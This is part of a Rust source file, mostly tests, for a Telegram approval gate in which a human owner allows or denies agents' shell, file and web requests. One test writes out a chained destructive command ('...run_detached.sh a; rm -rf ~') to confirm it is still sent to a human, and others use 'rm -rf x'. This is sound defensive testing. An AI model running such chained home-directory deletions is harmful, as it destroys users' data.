        ToolKind::WebSearch { domain } => format!("web_search: {domain}"),
        ToolKind::Other { subkind, detail } => format!("other:{subkind}: {detail}"),
    }
}

/// Human-readable summary line for the approval prompt.
///
/// Format: `🛡 [agent] vendor wants: <tool description>\n<detail>`
/// — kept compact so the keyboard fits on one phone screen.
pub fn approval_prompt(req: &ToolRequest) -> String {
    use crate::permissions::ToolKind;
    let action = match &req.tool {
        ToolKind::Shell { pattern } => format!("執行 shell: `{pattern}`"),
        ToolKind::FileRead { path } => format!("讀取檔案: `{path}`"),
        ToolKind::FileWrite { path } => format!("寫入檔案: `{path}`"),
        ToolKind::WebSearch { domain } => format!("網路搜尋: `{domain}`"),
        ToolKind::Other { subkind, detail } => format!("{subkind}: `{detail}`"),
    };
    let mut s = format!("🛡 [{}] ({}) 想要 {action}", req.agent, req.vendor);
    if !req.description.is_empty() {
        s.push('\n');
        s.push_str(&req.description);
    }
    if let Some(hint) = remember_hint(&req.tool) {
        s.push('\n');
        s.push_str(&hint);
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::permissions::{Decision, ToolKind};

    #[tokio::test]
    async fn approval_success_clears_the_real_message_keyboard() {
        use crate::bot::action_cards::tests::{request,respond};
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let pool=ApprovalPool::new();let resolver=pool.clone();
        let server=tokio::spawn(async move {
            let message=r#"{"ok":true,"result":{"message_id":41,"date":1,"chat":{"id":-123,"type":"supergroup","title":"test"},"text":"card"}}"#;
            let (s,body)=request(&listener).await;assert!(body.get("reply_markup").is_none());respond(s,message).await;
            let (s,body)=request(&listener).await;
            let data=body["reply_markup"]["inline_keyboard"][0][0]["callback_data"].as_str().unwrap();
            let callback=ApprovalCallback::from_data(data).unwrap();respond(s,message).await;
            assert!(resolver.resolve(&callback.id,Decision::AllowOnce).await);
            let (s,body)=request(&listener).await;
            // The click may win before activation's HTTP reply reaches the client:
            // either clear the confirmed card or delete the tracked in-flight card.
            assert_eq!(body["message_id"],41);
            if body.get("text").is_some() {
                assert!(body["text"].as_str().unwrap().contains("已處理"));
                assert!(body["reply_markup"]["inline_keyboard"].as_array().unwrap().is_empty());respond(s,message).await;
            } else {
                assert!(body.get("reply_markup").is_none());
                respond(s,r#"{"ok":true,"result":true}"#).await;
            }
        });
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let decision=tokio::time::timeout(Duration::from_secs(3),request_and_apply(&pool,&store,&bot,-123,Some(2),req())).await.unwrap();
        assert_eq!(decision,Decision::AllowOnce);
        server.await.unwrap();
    }


    const JOB_A: &str = "/bin/bash -lc 'bash scripts/run_detached.sh example-task-a python3 memory/測試/a/run.py'";
    const JOB_B: &str = "/bin/bash -lc 'bash scripts/run_detached.sh example-task-b python3 memory/測試/b/run.py'";
    const NO_KIND: &str = "/bin/bash -lc 'mkdir -p out && python3 - <<EOF\nprint(1)\nEOF'";

    fn shell_req(cmd: &str) -> ToolRequest {
        ToolRequest {
            agent: "編輯".into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell { pattern: cmd.into() },
            description: String::new(),
        }
    }

    #[test]
    fn a_card_waits_twelve_hours_unless_configured_otherwise() {
        assert_eq!(approval_timeout_from(None), Duration::from_secs(43_200));
        assert_eq!(approval_timeout_from(Some("not a number")), Duration::from_secs(43_200));
        assert_eq!(approval_timeout_from(Some("90")), Duration::from_secs(90));
        // The live function reads the env var through the same rule.
        let src = include_str!("approval.rs");
        let prod = &src[..src.find("#[cfg(test)]").unwrap_or(src.len())];
        let call = ["approval_timeout_", "from(std::env::var(\"KAGE_APPROVAL_TIMEOUT_SECS\")"].concat();
        assert!(prod.contains(&call), "approval_timeout no longer goes through the tested rule");
    }

    #[test]
    fn a_dead_card_says_why_in_words_a_person_uses() {
        assert_eq!(spoken_wait(Duration::from_secs(43_200)), "12 小時");
        assert_eq!(spoken_wait(Duration::from_secs(3600)), "1 小時");
        assert_eq!(spoken_wait(Duration::from_secs(5400)), "90 分鐘");
        assert_eq!(spoken_wait(Duration::from_secs(300)), "5 分鐘");
        let expired = unanswered_note(Unanswered::Expired, Duration::from_secs(43_200));
        assert!(expired.contains("等了 12 小時沒有回應") && expired.contains("過期"), "{expired}");
        let stopped = unanswered_note(Unanswered::TurnStopped, Duration::from_secs(43_200));
        assert!(stopped.contains("已被中斷") && !stopped.contains("過期") && !stopped.contains("小時"), "{stopped}");
    }

    /// A fake Telegram for one card: answers the two calls that put the card
    /// up, hands the test the "once" button's callback, then answers the call
    /// that freezes the card and returns the frozen text.
    async fn one_card(listener: tokio::net::TcpListener, up: tokio::sync::oneshot::Sender<ApprovalCallback>) -> Option<String> {
        use crate::bot::action_cards::tests::{request,respond};
        let message=r#"{"ok":true,"result":{"message_id":41,"date":1,"chat":{"id":-123,"type":"supergroup","title":"test"},"text":"card"}}"#;
        let (s,_)=request(&listener).await;respond(s,message).await;
        let (s,body)=request(&listener).await;
        let once=&body["reply_markup"]["inline_keyboard"][0][0];
        let callback=ApprovalCallback::from_data(once["callback_data"].as_str().unwrap()).unwrap();
        respond(s,message).await;
        let _=up.send(callback);
        let (s,body)=request(&listener).await;
        let frozen=body.get("text").and_then(|t|t.as_str()).map(str::to_string);
        if frozen.is_some() { respond(s,message).await; } else { respond(s,r#"{"ok":true,"result":true}"#).await; }
        frozen
    }

    #[tokio::test]
    async fn a_card_on_screen_holds_the_asking_turns_clock_until_it_is_answered() {
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let (up,card_up)=tokio::sync::oneshot::channel();
        let server=tokio::spawn(one_card(listener,up));
        let pool=ApprovalPool::new();
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let turn=crate::bot::turn_control::Control::new();
        let ask=crate::bot::turn_control::CURRENT.scope(turn.clone(),
            request_and_apply(&pool,&store,&bot,-123,Some(2),shell_req(NO_KIND)));
        tokio::pin!(ask);
        assert!(!crate::bot::turn_control::tests::waiting_on_a_person(&turn));
        let callback=tokio::select! {
            early=&mut ask => panic!("answered with nobody there: {early:?}"),
            callback=tokio::time::timeout(Duration::from_secs(5),card_up) => callback.unwrap().unwrap(),
        };
        assert!(crate::bot::turn_control::tests::waiting_on_a_person(&turn),"a card is up and the asking turn's clock is still running");
        assert!(pool.resolve(&callback.id,Decision::AllowOnce).await);
        let decision=tokio::time::timeout(Duration::from_secs(5),&mut ask).await.unwrap();
        assert_eq!(decision,Decision::AllowOnce);
        assert!(!crate::bot::turn_control::tests::waiting_on_a_person(&turn),"the card is answered but the turn's clock never restarted");
        server.await.unwrap();
    }

    /// With a 12-hour wait, ⏹ on the turn must take the card down with it —
    /// otherwise a dead turn leaves live buttons on screen for half a day.
    #[tokio::test]
    async fn stopping_the_turn_withdraws_its_card() {
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let (up,card_up)=tokio::sync::oneshot::channel();
        let server=tokio::spawn(one_card(listener,up));
        let pool=ApprovalPool::new();
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let turn=crate::bot::turn_control::Control::new();
        let ask=crate::bot::turn_control::CURRENT.scope(turn.clone(),
            request_and_apply(&pool,&store,&bot,-123,Some(2),shell_req(NO_KIND)));
        tokio::pin!(ask);
        let callback=tokio::select! {
            early=&mut ask => panic!("answered with nobody there: {early:?}"),
            callback=tokio::time::timeout(Duration::from_secs(5),card_up) => callback.unwrap().unwrap(),
        };
        // Let the client finish reading the reply that confirmed the card; a
        // card stopped mid-delivery is deleted instead of rewritten.
        assert!(tokio::time::timeout(Duration::from_millis(400),&mut ask).await.is_err());
        turn.cancel();
        let decision=tokio::time::timeout(Duration::from_secs(5),&mut ask).await
            .expect("the card kept waiting after its turn was stopped");
        assert_eq!(decision,Decision::DenyOnce);
        let frozen=tokio::time::timeout(Duration::from_secs(5),server).await.unwrap().unwrap()
            .expect("the card was not rewritten");
        assert!(frozen.contains("已被中斷") && frozen.contains("按鈕已失效"),"{frozen}");
        assert!(!frozen.contains("過期"),"{frozen}");
        assert!(!pool.resolve(&callback.id,Decision::AllowOnce).await,"a withdrawn card can still be answered");
    }

    /// The whole point, end to end through the gate a dispatcher calls: the
    /// owner presses ♾ once, and the next job — same script, different name —
    /// goes through without a card. Before this the second call asked again,
    /// every time, no matter how often ♾ was pressed.
    #[tokio::test]
    async fn pressing_always_once_stops_the_gate_asking_for_that_kind() {
        use crate::bot::action_cards::tests::{request,respond};
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let pool=ApprovalPool::new();let resolver=pool.clone();
        let server=tokio::spawn(async move {
            let message=r#"{"ok":true,"result":{"message_id":41,"date":1,"chat":{"id":-123,"type":"supergroup","title":"test"},"text":"card"}}"#;
            let (s,_)=request(&listener).await;respond(s,message).await;
            let (s,body)=request(&listener).await;
            // The card says what ♾ will remember, and the button is named for it.
            let card=body["text"].as_str().unwrap_or_default().to_string();
            let always=&body["reply_markup"]["inline_keyboard"][0][1];
            let label=always["text"].as_str().unwrap().to_string();
            let callback=ApprovalCallback::from_data(always["callback_data"].as_str().unwrap()).unwrap();
            respond(s,message).await;
            assert_eq!(callback.decision,Decision::AllowAlways);
            assert!(resolver.resolve(&callback.id,Decision::AllowAlways).await);
            let (s,body)=request(&listener).await;
            let frozen=body.get("text").and_then(|t|t.as_str()).map(str::to_string);
            if frozen.is_some() { respond(s,message).await; } else { respond(s,r#"{"ok":true,"result":true}"#).await; }
            // From here on the gate must not contact TG at all.
            let asked_again=tokio::time::timeout(Duration::from_millis(700),listener.accept()).await.is_ok();
            (card,label,frozen,asked_again)
        });
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let gate=DefaultApprovalGate::new(pool,store.clone(),bot,-123,HashMap::new(),HashMap::new(),UnrestrictedAgents::default());

        let first=tokio::time::timeout(Duration::from_secs(5),gate.check_and_approve(shell_req(JOB_A))).await.unwrap();
        assert_eq!(first,Decision::AllowAlways);
        let second=tokio::time::timeout(Duration::from_secs(5),gate.check_and_approve(shell_req(JOB_B))).await.unwrap();
        assert_eq!(second,Decision::AllowOnce,"the same kind of command was asked about again");

        let (card,label,frozen,asked_again)=server.await.unwrap();
        assert!(!asked_again,"the gate sent another card for a kind that was already allowed");
        assert_eq!(label,"♾ 這一類都同意");
        // The outbound layer renders `…` as <code>…</code>, so match around it.
        let says_kind=|text:&str,lead:&str| text.split(lead).nth(1)
            .is_some_and(|rest| rest.contains("bash scripts/run_detached.sh") && rest.contains("開頭的指令")
                && !rest.contains("example-task-a"));
        assert!(says_kind(&card,"按 ♾ 會記住："),"{card}");
        if let Some(frozen)=frozen {
            assert!(says_kind(&frozen,"已處理：同意，並記住"),"{frozen}");
        }
        // A compound command of the same script is still a question for a human.
        assert_eq!(
            store.check(&shell_req("/bin/bash -lc 'bash scripts/run_detached.sh a; rm -rf ~'")).await,
            Permission::Ask
        );
    }

    /// The card tells the truth about what ♾ will do, in both cases, before
    /// anyone presses — and says nothing extra for paths and domains.
    #[test]
    fn the_card_says_what_always_will_remember() {
        let with_kind = approval_prompt(&shell_req(JOB_A));
        assert!(
            with_kind.contains("按 ♾ 會記住：`bash scripts/run_detached.sh` 開頭的指令，之後不再問"),
            "{with_kind}"
        );
        let without = approval_prompt(&shell_req(NO_KIND));
        assert!(
            without.contains("沒辦法歸類，只會記住完全相同的這一串"),
            "{without}"
        );
        assert!(!without.contains("開頭的指令"), "{without}");

        let mut path = shell_req("x");
        path.tool = ToolKind::FileWrite { path: "/tmp/x".into() };
        assert!(!approval_prompt(&path).contains("♾"));
    }

    #[test]
    fn the_always_button_is_named_for_what_it_remembers() {
        let label = |tool: &ToolKind| {
            let kb = build_keyboard("000000001", tool);
            // Position and wire format are unchanged: row 0, second button, `aa`.
            assert_eq!(kb["inline_keyboard"][0][1]["callback_data"], "appr:000000001:aa");
            kb["inline_keyboard"][0][1]["text"].as_str().unwrap().to_string()
        };
        assert_eq!(label(&ToolKind::Shell { pattern: JOB_A.into() }), "♾ 這一類都同意");
        assert_eq!(label(&ToolKind::Shell { pattern: NO_KIND.into() }), "♾ 這一串都同意");
        assert_eq!(label(&ToolKind::FileWrite { path: "/tmp/x".into() }), "♾ 同意 + 加白名單");
        assert_eq!(label(&ToolKind::WebSearch { domain: "example.org".into() }), "♾ 同意 + 加白名單");
    }

    #[test]
    fn the_confirmation_says_what_was_remembered() {
        let kind = ToolKind::Shell { pattern: JOB_A.into() };
        let exact = ToolKind::Shell { pattern: NO_KIND.into() };
        let path = ToolKind::FileRead { path: "/tmp/x".into() };
        assert_eq!(
            decision_note(Some(&kind), Decision::AllowAlways),
            "同意，並記住 `bash scripts/run_detached.sh` 開頭的指令之後不再問"
        );
        assert!(decision_note(Some(&exact), Decision::AllowAlways).contains("完全相同的這一串"));
        assert_eq!(decision_note(Some(&path), Decision::AllowAlways), "同意並加入白名單");
        assert_eq!(decision_note(None, Decision::AllowAlways), "同意並加入白名單");
        // A kind is only ever mentioned for allow-always.
        for d in [Decision::AllowOnce, Decision::DenyOnce, Decision::DenyAlways] {
            assert!(!decision_note(Some(&kind), d).contains("run_detached"), "{d:?}");
        }
        assert_eq!(decision_note(Some(&kind), Decision::AllowOnce), "同意一次");
        assert_eq!(decision_note(Some(&kind), Decision::DenyOnce), "拒絕一次");
        assert!(decision_note(Some(&kind), Decision::DenyAlways).starts_with("永久拒絕"));
    }

    /// What the card promises and what the store writes come from the same
    /// derivation. If they ever diverge the card is lying.
    #[test]
    fn the_card_and_the_store_agree_on_what_is_remembered() {
        for cmd in [JOB_A, JOB_B, NO_KIND, "git push origin main", "rm -rf x", "python3 -c 'x'"] {
            let tool = ToolKind::Shell { pattern: cmd.into() };
            let stored = crate::permissions::store::remembered_tool(&tool, Decision::AllowAlways);
            match remembers(&tool) {
                Remembers::Kind(kind) => assert_eq!(stored, ToolKind::Shell { pattern: kind }, "{cmd}"),
                Remembers::ExactCommand => assert_eq!(stored, tool, "{cmd}"),
                Remembers::Target => panic!("a shell command is never Target: {cmd}"),
            }
        }
    }

    /// The button handler must read the request *before* it resolves the wait
    /// (resolve drops it) and build its text from `decision_note` — otherwise
    /// the card is frozen to a line that does not say what was remembered.
    /// Asserted on the call site, test region cut off, needles built at run time.
    #[test]
    fn the_button_handler_says_what_a_click_remembered() {
        let src = include_str!("teloxide_runner.rs");
        let prod = &src[..src.find("#[cfg(test)]").unwrap_or(src.len())];
        let code: String = prod
            .lines()
            .filter(|l| !l.trim_start().starts_with("//"))
            .collect::<Vec<_>>()
            .join("\n");
        let start = code
            .find(&["ApprovalCallback::", "from_data(data)"].concat())
            .expect("approval callback branch");
        let branch = &code[start..];
        let branch = &branch[..branch.find("return Ok(());").unwrap_or(branch.len())];
        let peek = branch.find(&["approval_pool.", "peek_request("].concat());
        let resolve = branch.find(&[".", "resolve(&appr.id"].concat());
        assert!(
            matches!((peek, resolve), (Some(p), Some(r)) if p < r),
            "the handler no longer reads the request before resolving it"
        );
        assert_eq!(
            branch.matches(&["decision_", "note("].concat()).count(),
            2,
            "both the late-click answer and the frozen card text must come from decision_note"
        );
        assert!(
            branch.contains(&["asked.as_ref().map(|r| &r", ".tool)"].concat()),
            "the frozen card text is not built from the request that was asked"
        );
    }

    #[tokio::test]
    async fn pool_peek_does_not_consume_the_request() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &shell_req(JOB_A)).await;
        assert_eq!(pool.peek_request(&id).await.map(|r| r.tool), Some(shell_req(JOB_A).tool));
        assert!(pool.peek_request("nope").await.is_none());
        // Still there for the late-click path.
        assert!(pool.take_retained(&id).await.is_some());
        assert!(pool.peek_request(&id).await.is_none());
    }

    #[tokio::test]
    async fn first_approval_delivery_failure_retries_the_same_request() {
        use crate::bot::action_cards::tests::{request,respond};
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let pool=ApprovalPool::new();let resolver=pool.clone();
        let server=tokio::spawn(async move {
            let message=r#"{"ok":true,"result":{"message_id":41,"date":1,"chat":{"id":-123,"type":"supergroup","title":"test"},"text":"card"}}"#;
            let (s,_)=request(&listener).await;
            respond(s,r#"{"ok":false,"error_code":500,"description":"temporary failure"}"#).await;
            let (s,body)=request(&listener).await;
            assert!(body.get("reply_markup").is_none());respond(s,message).await;
            let (s,body)=request(&listener).await;
            let data=body["reply_markup"]["inline_keyboard"][0][0]["callback_data"].as_str().unwrap();
            let callback=ApprovalCallback::from_data(data).unwrap();respond(s,message).await;
            assert!(resolver.resolve(&callback.id,Decision::AllowOnce).await);
            let (s,body)=request(&listener).await;
            assert_eq!(body["message_id"],41);
            if body.get("text").is_some() {
                assert!(body["reply_markup"]["inline_keyboard"].as_array().unwrap().is_empty());respond(s,message).await;
            } else {
                assert!(body.get("reply_markup").is_none());respond(s,r#"{"ok":true,"result":true}"#).await;
            }
        });
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let decision=tokio::time::timeout(Duration::from_secs(12),request_and_apply(&pool,&store,&bot,-123,Some(2),req())).await.unwrap();
        if decision!=Decision::AllowOnce { server.abort(); }
        assert_eq!(decision,Decision::AllowOnce);
        server.await.unwrap();
    }

    #[tokio::test]
    async fn confirmed_approval_survives_a_permanent_refresh_error() {
        use crate::bot::action_cards::tests::{request,respond};
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let pool=ApprovalPool::new();let resolver=pool.clone();
        let server=tokio::spawn(async move {
            let message=r#"{"ok":true,"result":{"message_id":41,"date":1,"chat":{"id":-123,"type":"supergroup","title":"test"},"text":"card"}}"#;
            let (s,_)=request(&listener).await;respond(s,message).await;
            let (s,body)=request(&listener).await;
            let data=body["reply_markup"]["inline_keyboard"][0][0]["callback_data"].as_str().unwrap();
            let callback=ApprovalCallback::from_data(data).unwrap();respond(s,message).await;
            let (s,body)=request(&listener).await;
            assert!(body.get("message_id").is_none(),"next request must be the refresh");
            respond(s,r#"{"ok":false,"error_code":400,"description":"Bad Request: TOPIC_CLOSED"}"#).await;
            // The failed refresh must not delete the usable card or resolve the request.
            assert!(tokio::time::timeout(Duration::from_millis(150),listener.accept()).await.is_err());
            assert!(resolver.resolve(&callback.id,Decision::AllowOnce).await);
            let (s,body)=request(&listener).await;
            assert_eq!(body["message_id"],41);
            assert!(body["text"].as_str().unwrap().contains("已處理"));
            assert!(body["reply_markup"]["inline_keyboard"].as_array().unwrap().is_empty());respond(s,message).await;
        });
        let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let result=tokio::time::timeout(Duration::from_secs(28),request_and_apply(&pool,&store,&bot,-123,Some(2),req())).await;
        assert_eq!(result.unwrap(),Decision::AllowOnce);
        server.await.unwrap();
    }

    #[tokio::test]
    async fn permanent_approval_delivery_error_denies_without_waiting_for_a_click() {
        use crate::bot::action_cards::tests::{request,respond};
        let listener=tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let bot=crate::bot::outbound::Tg::new(teloxide::Bot::new("123:test").set_api_url(format!("http://{}",listener.local_addr().unwrap()).parse().unwrap()));
        let server=tokio::spawn(async move {
            let (s,_)=request(&listener).await;
            respond(s,r#"{"ok":false,"error_code":400,"description":"Bad Request: message thread not found"}"#).await;
        });
        let pool=ApprovalPool::new();let dir=tempfile::tempdir().unwrap();let store=PermissionStore::from_data_dir(dir.path());
        let decision=tokio::time::timeout(Duration::from_secs(2),request_and_apply(&pool,&store,&bot,-123,Some(2),req())).await;
        server.await.unwrap();
        assert_eq!(decision.unwrap(),Decision::DenyOnce);
    }

    fn req() -> ToolRequest {
        ToolRequest {
            agent: "travel".into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell {
                pattern: "git status".into(),
            },
            description: "查 git 狀態".into(),
        }
    }

    #[tokio::test]
    async fn pool_register_resolve_round_trip() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let rx = pool.register(id.clone(), &req()).await;

        assert!(pool.resolve(&id, Decision::AllowAlways).await);
        let got = rx.await.unwrap();
        assert_eq!(got, Decision::AllowAlways);
    }

    #[tokio::test]
    async fn pool_resolve_unknown_id_returns_false() {
        let pool = ApprovalPool::new();
        assert!(!pool.resolve("nonexistent", Decision::AllowOnce).await);
    }

    #[tokio::test]
    async fn pool_double_resolve_second_returns_false() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &req()).await;
        assert!(pool.resolve(&id, Decision::AllowOnce).await);
        // The id was consumed on first resolve — second click is a no-op.
        assert!(!pool.resolve(&id, Decision::DenyOnce).await);
    }

    #[tokio::test]
    async fn pool_cancel_drops_entry() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &req()).await;
        pool.cancel(&id).await;
        // No sender left → resolve returns false.
        assert!(!pool.resolve(&id, Decision::AllowOnce).await);
    }

    #[tokio::test]
    async fn pool_unique_ids() {
        let pool = ApprovalPool::new();
        let a = pool.next_id();
        let b = pool.next_id();
        let c = pool.next_id();
        assert_ne!(a, b);
        assert_ne!(b, c);
    }


    #[tokio::test]
    async fn pool_retains_request_across_timeout_for_late_click() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &req()).await;
        // Simulate the dispatcher's approval timing out.
        pool.cancel(&id).await;
        // The oneshot is gone, so a late click can't resolve...
        assert!(!pool.resolve(&id, Decision::AllowAlways).await);
        // ...but the request survives so the handler can persist the rule.
        let got = pool
            .take_retained(&id)
            .await
            .expect("request retained past timeout");
        assert_eq!(got.agent, "travel");
    }

    #[tokio::test]
    async fn pool_resolve_clears_retained() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &req()).await;
        // In-time click resolves; request_and_apply persists it, so nothing
        // is left for a late click to double-apply.
        assert!(pool.resolve(&id, Decision::AllowAlways).await);
        assert!(pool.take_retained(&id).await.is_none());
    }

    #[tokio::test]
    async fn pool_take_retained_unknown_returns_none() {
        let pool = ApprovalPool::new();
        assert!(pool.take_retained("nonexistent").await.is_none());
    }

    #[tokio::test]
    async fn pool_take_retained_consumes_entry() {
        let pool = ApprovalPool::new();
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &req()).await;
        pool.cancel(&id).await;
        assert!(pool.take_retained(&id).await.is_some());
        // Second late click finds nothing.
        assert!(pool.take_retained(&id).await.is_none());
    }

    /// End-to-end 2a + 2b: a late whitelist click after timeout persists
    /// the rule to disk so (a) the same request stops re-prompting and
    /// (b) the rule survives a kage restart.
    #[tokio::test]
    async fn late_whitelist_click_persists_and_survives_restart() {
        use tempfile::TempDir;
        let tmp = TempDir::new().unwrap();
        let store = PermissionStore::from_data_dir(tmp.path());
        let pool = ApprovalPool::new();
        let request = req();

        // Approval requested, then the 1h window times out.
        let id = pool.next_id();
        let _rx = pool.register(id.clone(), &request).await;
        pool.cancel(&id).await;
        assert_eq!(store.check(&request).await, Permission::Ask);

        // Owner clicks "同意 + 加白名單" an hour later. resolve() is a
        // no-op, so the handler falls back to the retained request.
        assert!(!pool.resolve(&id, Decision::AllowAlways).await);
        let retained = pool.take_retained(&id).await.expect("retained");
        store.apply_decision(&retained, Decision::AllowAlways).await;

        // 2a: the whitelist add took effect despite the timeout.
        assert_eq!(store.check(&request).await, Permission::Allow);
        // 2b: it survives a restart (reload from the same dir).
        let store2 = PermissionStore::from_data_dir(tmp.path());
        assert_eq!(store2.check(&request).await, Permission::Allow);
    }

    #[test]
    fn callback_round_trip_all_decisions() {
        for d in [
            Decision::AllowOnce,
            Decision::AllowAlways,
            Decision::DenyOnce,
            Decision::DenyAlways,
        ] {
            let cb = ApprovalCallback {
                id: "000000042".into(),
                decision: d,
            };
            let data = cb.to_data();
            assert!(data.len() <= 64, "callback_data too long: {}", data);
            let back = ApprovalCallback::from_data(&data).unwrap();
            assert_eq!(back, cb);
        }
    }

    #[test]
    fn callback_rejects_unknown_action() {
        assert!(ApprovalCallback::from_data("appr:1:xx").is_none());
        assert!(ApprovalCallback::from_data("appr::ao").is_none());
        assert!(ApprovalCallback::from_data("nope:1:ao").is_none());
        assert!(ApprovalCallback::from_data("").is_none());
    }

    #[test]
    fn approval_prompt_renders_shell() {
        let r = req();
        let s = approval_prompt(&r);
        assert!(s.contains("[travel]"));
        assert!(s.contains("codex"));
        assert!(s.contains("git status"));
        assert!(s.contains("查 git 狀態"));
    }

    #[test]
    fn approval_prompt_renders_each_tool_kind() {
        let mut r = req();
        r.tool = ToolKind::FileRead {
            path: "./CONTEXT.md".into(),
        };
        assert!(approval_prompt(&r).contains("讀取檔案"));
        r.tool = ToolKind::FileWrite {
            path: "/tmp/x".into(),
        };
        assert!(approval_prompt(&r).contains("寫入檔案"));
        r.tool = ToolKind::WebSearch {
            domain: "wikipedia.org".into(),
        };
        assert!(approval_prompt(&r).contains("網路搜尋"));
        r.tool = ToolKind::Other {
            subkind: "mcp_tool".into(),
            detail: "list_calendar".into(),
        };
        assert!(approval_prompt(&r).contains("list_calendar"));
    }

    #[test]
    fn tool_summary_renders_each_kind() {
        assert_eq!(
            tool_summary(&ToolKind::Shell {
                pattern: r#"bash -lc "git push""#.into()
            }),
            r#"shell: bash -lc "git push""#
        );
        assert_eq!(
            tool_summary(&ToolKind::FileRead {
                path: "./CONTEXT.md".into()
            }),
            "file_read: ./CONTEXT.md"
        );
        assert_eq!(
            tool_summary(&ToolKind::FileWrite {
                path: "/tmp/x".into()
            }),
            "file_write: /tmp/x"
        );
        assert_eq!(
            tool_summary(&ToolKind::WebSearch {
                domain: "wikipedia.org".into()
            }),
            "web_search: wikipedia.org"
        );
        assert_eq!(
            tool_summary(&ToolKind::Other {
                subkind: "mcp_tool".into(),
                detail: "list_calendar".into()
            }),
            "other:mcp_tool: list_calendar"
        );
    }


    fn build_gate(
        agent_cwd: HashMap<String, PathBuf>,
        unrestricted: UnrestrictedAgents,
    ) -> DefaultApprovalGate {
        // Empty store: every store.check() returns Permission::Ask, so the
        // only way a request resolves to AllowOnce without hitting TG is via
        // the kage-layer pre-checks.
        let store_dir = tempfile::TempDir::new().unwrap();
        let store = PermissionStore::from_data_dir(store_dir.path());
        DefaultApprovalGate::new(
            ApprovalPool::new(),
            store,
            crate::bot::outbound::Tg::new(teloxide::Bot::new("123456:test-token")),
            0,
            HashMap::new(),
            agent_cwd,
            unrestricted,
        )
    }

    /// The real gate answers from the store it checks requests against, and
    /// an unrestricted agent is never held to it.
    #[tokio::test]
    async fn the_gate_knows_whose_stored_answer_is_never() {
        let gate = build_gate(HashMap::new(), UnrestrictedAgents::from_names(["free"]));
        let never = |agent: &str| ToolRequest {
            agent: agent.into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell { pattern: "rm -rf x".into() },
            description: "shell".into(),
        };
        assert!(!gate.has_denials("held", "codex").await);
        gate.store.apply_decision(&never("held"), Decision::DenyAlways).await;
        gate.store.apply_decision(&never("free"), Decision::DenyAlways).await;
        gate.store.apply_decision(&never("once"), Decision::DenyOnce).await;
        assert!(gate.has_denials("held", "codex").await);
        assert!(!gate.has_denials("free", "codex").await);
        assert!(!gate.has_denials("once", "codex").await, "no to one request is not never");
    }

    #[tokio::test]
    async fn unrestricted_agent_auto_allows_any_request() {
        let gate = build_gate(
            HashMap::new(),
            UnrestrictedAgents::from_names(["總管"]),
        );
        // Even an outside-cwd file write — supervisor bypasses everything.
        let r = ToolRequest {
            agent: "總管".into(),
            vendor: "codex".into(),
            tool: ToolKind::FileWrite {
                path: "C:/Windows/system32/x.dll".into(),
            },
            description: "cross-memory read".into(),
        };
        assert_eq!(gate.check_and_approve(r).await, Decision::AllowOnce);
    }

    /// The merge lock is decided before every auto-allow: an agent that is
    /// otherwise never asked is refused a merge and a push to a protected
    /// branch, with no card and nothing remembered.
    #[tokio::test]
    async fn merge_lock_refuses_an_unrestricted_agent_before_the_auto_allow() {
        let gate = build_gate(HashMap::new(), UnrestrictedAgents::from_names(["hub"]));
        for command in [
            "gh pr merge 12 --merge",
            "/bin/bash -lc 'cd /work/project && gh pr merge 12 --merge --match-head-commit 0123abc'",
            "gh api -X PUT repos/example/project/pulls/12/merge",
            "/bin/bash -lc gh pr merge 12 --merge",
            "git push origin develop",
            "/bin/bash -lc 'git push origin HEAD:develop'",
            "git -C /work/project push origin HEAD:refs/heads/main",
        ] {
            let decision = gate.check_and_approve(shell_req_for("hub", command)).await;
            assert_eq!(decision, Decision::DenyOnce, "{command}");
        }
        assert!(!gate.has_denials("hub", "codex").await, "a refusal by the lock is not a stored answer");
        // Everything else is still never asked.
        for command in ["gh pr view 12", "gh pr create --base develop --title x", "git push origin feat/thing"] {
            let decision = gate.check_and_approve(shell_req_for("hub", command)).await;
            assert_eq!(decision, Decision::AllowOnce, "{command}");
        }
    }

